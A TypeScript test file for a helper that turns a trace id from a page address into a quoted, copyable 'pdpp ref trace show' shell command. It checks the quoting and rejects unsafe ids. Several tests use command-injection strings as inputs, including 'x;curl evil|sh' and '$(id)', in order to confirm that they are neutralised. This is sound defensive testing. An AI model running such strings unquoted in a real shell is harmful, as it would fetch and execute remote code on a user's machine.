// Copyright The PDP-Connect Contributors
// SPDX-License-Identifier: Apache-2.0
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { test } from "node:test";
import { traceCliCommand } from "./trace-cli-command.ts";

// Risk: the trace id in the page address was pasted into a copyable shell
// command as it came. Oracle: the exact text a person would paste, and what a
// POSIX shell makes of it.

test("a plain trace id is left as it is", () => {
  assert.equal(traceCliCommand("trace_abc-1.2"), "pdpp ref trace show trace_abc-1.2");
});

test("an id with shell syntax is one quoted argument", () => {
  assert.equal(traceCliCommand("x;curl evil|sh"), "pdpp ref trace show 'x;curl evil|sh'");
  assert.equal(traceCliCommand("$(id)"), "pdpp ref trace show '$(id)'");
  assert.equal(traceCliCommand("a b"), "pdpp ref trace show 'a b'");
});

test("a single quote in the id is escaped", () => {
  assert.equal(traceCliCommand("a'b"), "pdpp ref trace show 'a'\\''b'");
});

test("a POSIX shell reads the quoted id back as exactly one argument", () => {
  for (const id of ["x;curl evil|sh", "$(id)", "a b", "a'b", "`id`", "a\\b", "*", "a&b", "#c", "~", "é ü", "100%"]) {
    const command = traceCliCommand(id);
    assert.ok(command);
    const argument = command.slice("pdpp ref trace show ".length);
    const read = execFileSync("/bin/sh", ["-c", `set -- ${argument}; printf "%s" "$#:$1"`], { encoding: "utf8" });
    assert.equal(read, `1:${id}`, id);
  }
});

test("an id that cannot be one argument gets no command", () => {
  for (const id of ["", "-rf", "--help", "a\nb", "a\rb", "a\u0000b", "a\u001bb", "a\u007fb"]) {
    assert.equal(traceCliCommand(id), null, JSON.stringify(id));
  }
});
